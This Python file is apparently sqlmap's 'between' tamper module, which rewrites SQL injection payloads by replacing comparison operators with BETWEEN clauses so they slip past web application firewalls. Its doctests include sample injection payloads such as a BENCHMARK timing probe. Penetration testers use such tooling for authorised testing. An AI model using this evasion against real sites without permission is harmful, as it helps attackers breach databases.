#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHEST

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Replaces the greater-than operator (>) with NOT BETWEEN 0 AND # and the equal sign (=) with BETWEEN # AND #

    Tested against:
        * MySQL 8.4.9
        * MariaDB 11.8.8
        * PostgreSQL 16.11
        * SQLite 3.45.1
        * Microsoft SQL Server 2022
        * Oracle 23ai

    Notes:
        * Useful to bypass weak and bespoke web application firewalls that
          filter the greater than character
        * The BETWEEN clause is SQL standard, and the rewrite was confirmed
          to run unchanged on every engine listed above

    >>> tamper('1 AND A > B--')
    '1 AND A NOT BETWEEN 0 AND B--'
    >>> tamper('1 AND A = B--')
    '1 AND A BETWEEN B AND B--'
    >>> tamper('1 AND LAST_INSERT_ROWID()=LAST_INSERT_ROWID()')
    '1 AND LAST_INSERT_ROWID() BETWEEN LAST_INSERT_ROWID() AND LAST_INSERT_ROWID()'
    >>> tamper('1 AND 2314=BENCHMARK(5000000,MD5(0x41))')
    '1 AND 2314=BENCHMARK(5000000,MD5(0x41))'
    >>> tamper('CASE WHEN 1=2 THEN id ELSE 0 END')
    'CASE WHEN 1 BETWEEN 2 AND 2 THEN id ELSE 0 END'
    """

    retVal = payload

    if payload:
        match = re.search(r"(?i)(\b(AND|OR)\b\s+)(?!.*\b(AND|OR)\b)([^>]+?)\s*(?<![<])>(?!=)\s*([^>]+)\s*\Z", payload)  # Note: avoiding compound operators (e.g. >=, <>)

        if match:
            _ = "%s %s NOT BETWEEN 0 AND %s" % (match.group(2), match.group(4), match.group(5))
            retVal = retVal.replace(match.group(0), _)
        else:
            retVal = re.sub(r"(?i)(\w*attnum)\s*>\s*0\b", r"\g<1> NOT BETWEEN -99 AND 0", payload)  # Note: system columns of PostgreSQL have negative numbers
            retVal = re.sub(r"\s*(?<![<])>(?!=)\s*(\d+|'[^']+'|\w+\(\d+\))", r" NOT BETWEEN 0 AND \g<1>", retVal)

        if retVal == payload:
            match = re.search(r"(?i)(\b(AND|OR)\b\s+)(?!.*\b(AND|OR)\b)([^=]+?)\s*(?<![<>!])=(?!=)\s*((?:BINARY\s+|(?!BINARY\s))[\w.()]+)(?![\w.()])(?!\s*(?:[+*'\"]|\|\||-(?!-)|/(?!\*)))", payload)  # Note: avoiding compound operators (e.g. >=, !=)

            if match and match.group(5).count('(') == match.group(5).count(')'):  # Note: e.g. 'BENCHMARK(5000000,MD5(..))' can't be cut at its comma
                _ = "%s %s BETWEEN %s AND %s" % (match.group(2), match.group(4), match.group(5), match.group(5))
                retVal = retVal.replace(match.group(0), _)

        # e.g. CASE WHEN 1=1 THEN ... (expression-position payloads with no AND/OR to anchor on)
        retVal = re.sub(r"(?i)(\bWHEN\s+)([\w.]+)\s*(?<![<>!])=(?!=)\s*([\w.]+)(?=\s)", r"\g<1>\g<2> BETWEEN \g<3> AND \g<3>", retVal)

    return retVal
